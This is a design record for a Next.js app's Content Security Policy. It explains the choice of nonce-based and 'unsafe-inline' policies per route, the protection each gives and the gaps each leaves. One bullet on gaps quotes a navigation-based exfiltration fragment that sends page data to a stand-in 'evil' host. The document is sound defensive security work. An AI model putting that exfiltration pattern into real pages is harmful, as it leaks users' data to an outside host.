# ADR-002: Content Security Policy for the web app

- **Status:** Proposed — maintainer to confirm. The maintainer's decision on #44 was conditional ("hash-based CSP if it doesn't add too much complexity"); the implementer judged that the condition fails and took the issue's fallback, option 2.
- **Date:** 2026-11-29
- **Related Issue / Requirement:** `#44`, `SEC-01`, `SEC-07`, `PERF-01`, `PERF-03`, 02-architecture §4.6

## Context

SEC-01 asks for a strict Content Security Policy. Two constraints shape it:

- **The CDN caches HTML.** `/course/*`, `/templates/*` and `/p/*` are cached at the CDN (§4.6). A nonce in a cached page is the same for every viewer until the entry expires, so it is no longer a per-response secret.
- **Next.js inlines scripts.** We measured what Next 16.4 emits on our routes (standalone build, `/course/00105`):
  - our theme script in `<head>` (a constant string);
  - `<script src="/_next/static/…" async>` chunk tags;
  - `(self.__next_f=self.__next_f||[]).push([0])` (constant);
  - a Turbopack bootstrap `<script id="_R_">` listing the route's chunks;
  - **about 40 `self.__next_f.push([1,"…"])` scripts carrying the RSC payload**, i.e. the page's own data, split into chunks of a few KB.

  The payload scripts change with every course, term and data release, so they can't be hashed at build time. Next has no option to move them out of inline scripts (`server/app-render/use-flight-response.js` always writes them inline). Blocking them breaks hydration, and Next's own pages need it.

So a build-time `script-src 'self' 'sha256-…'` policy is impossible on any route, and `'strict-dynamic'` doesn't help: it only trusts scripts *created by* trusted scripts, while the payload scripts are parser-inserted. Next's experimental SRI (`experimental.sri`) only adds `integrity` to the external chunks; the inline payload remains.

## Decision

Two policies, both set per request in `web/proxy.ts`, which now runs for every request except `/_next/static`, `/_next/image` and a fixed list of asset extensions (`ico png jpg jpeg svg webp gif css js map txt xml webmanifest woff2`), so dotted paths such as `/search.php` or `/p/abc.html` still get a policy. `next.config.ts` adds a static `frame-ancestors 'none'` policy to every response as a fallback for anything the proxy skips:

**Uncached pages** (`/`, `/search`, `/connect`, the root 404, and later `/s/*` and signed-in pages): a fresh nonce per request.

```
default-src 'self'; script-src 'self' 'nonce-<random>' 'strict-dynamic'; style-src 'self' 'unsafe-inline';
img-src 'self' data:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none';
form-action 'self'; frame-ancestors 'none'
```

Next reads the nonce from the request's CSP header and puts it on its own scripts. The root layout reads `x-nonce` for the theme script. These pages are already rendered per request (`dynamic = "force-dynamic"`) and never cached.

**CDN-cached pages** (`/course/*`, `/templates/*`, `/p/*`): the same policy with `script-src 'self' 'unsafe-inline'` instead of the nonce.

Both policies leave out `'unsafe-eval'` (production React and Next don't use eval; `next dev` gets it). `style-src` keeps `'unsafe-inline'` because React `style={}` attributes (bar heights, grid columns) can't carry a nonce. `upgrade-insecure-requests` and HSTS belong at the CDN, not here: the e2e server runs on plain `http://localhost`.

No hash is generated: with a nonce the theme script doesn't need one, and on cached pages `'unsafe-inline'` already allows it (a hash would make the browser ignore `'unsafe-inline'` and block Next's payload).

The other headers (`nosniff`, `Referrer-Policy`, `X-Frame-Options`, `Permissions-Policy`) stay in `next.config.ts`.

### What this protects

- **Everywhere:** no script, style, font, image or connection to another origin. An injected script can't load more code or `fetch()` data out (`connect-src 'self'`). No `eval`/`new Function`/string timers, no plugins, no `<base>` hijacking, no form posts to other sites, no framing.
- **Uncached pages:** inline-script injection is blocked too. `/search` is where URL input (`q`, `tname`, filters) is reflected into the page, so reflected XSS, the most common kind, gets a full nonce-based CSP.

### What it doesn't protect

- **On course pages, an injected inline `<script>` would run.** The defence there is the layers before CSP: React escapes all text, scraped DTU HTML is allow-list sanitised at ingest and again on render (`SafeHtml`, SEC-01), and scraped text elsewhere is rendered as plain text (`*_untrusted`, SEC-06). The CSP still limits what such a script can do (no other origin, no eval). There is no user state on these pages to steal (§4.6 anonymous shell).
- An injected script on a cached page runs **on our origin**. `connect-src 'self'` stops it sending data elsewhere, but not calling our own `/api`. Today nothing there acts as the viewer. Once sign-in exists, such a script could read and write the viewer's plans with their cookie. So the cached-page policy must be revisited before sign-in or cookie-authenticated writes ship (M3).
- **Client-side navigation keeps the first page's policy.** A browser applies the CSP of the document it loaded. Following a `<Link>` from a course page (relaxed) to `/search` keeps the relaxed policy for the rest of that tab's session until a full page load. The reverse direction keeps the stricter one.
- Navigation-based exfiltration (`location = "https://evil/?" + …`) isn't covered by any CSP directive.
- Only the proxy decides the nonce: it deletes any client-sent `x-nonce` header on every request before the layout reads it.

## Alternatives Considered

- **Build-time hashes only (option 1 in #44):** impossible, see Context.
- **Per-response hashes:** buffer each HTML response, hash every inline script, put the hashes in the header. Cache-friendly (same body, same hashes) and genuinely strict. It needs a wrapper around the standalone `server.js` that patches Node's response, turning off Next's compression (it wraps `res.write`) and streaming, and a header of about 40 × 52 bytes per course page that grows with the payload. Too much fragile code around Next internals for now. Doing the same at the CDN edge (a Cloudflare Worker with `HTMLRewriter`) is the cleaner version of this; it belongs to `infra/`.
- **Nonce everywhere (option 3):** the nonce on cached course pages would be shared by every viewer for up to a day (`stale-while-revalidate`), which §4.6 rules out, or we give up CDN caching of HTML (PERF-01).
- **One relaxed policy everywhere (`'unsafe-inline'` on every page):** simplest (a static header), but gives up real protection on the pages that reflect URL input for about 10 lines of proxy code.

## Consequences

- `web/proxy.ts` runs on every page request, not only `/course/*`. It does no I/O; the cost is one `randomUUID()` per uncached request.
- New routes are uncached (nonce) by default. A route added to the CDN cache rule must also be added to `CDN_CACHED` in `proxy.ts`, or the CDN serves one nonce to every viewer and it stops being a secret. The e2e test checks the policy per route.
- Third-party scripts can't be added without changing this ADR. Umami (ADR-001) is served from our own domain, so it fits `script-src 'self'` and `connect-src 'self'`; on nonce pages its tag needs the nonce or must be loaded by a trusted script.
- e2e (`web/e2e/smoke.spec.ts`) asserts the header on every route type and loads each page with zero CSP violations, the theme script applied and the page hydrated.

## Revisit Trigger

- Next.js offers a way to emit the RSC payload as non-script data or with per-response hashes, or
- we add an edge worker at the CDN (then per-response hashes on cached pages become cheap), or
- **before sign-in or cookie-authenticated writes ship (M3)**: an injected script on a relaxed page could then act as the viewer through `/api`, or
- a course page starts rendering user-generated content (shared plans on `/p/*` count: recheck before SHR-08 ships).
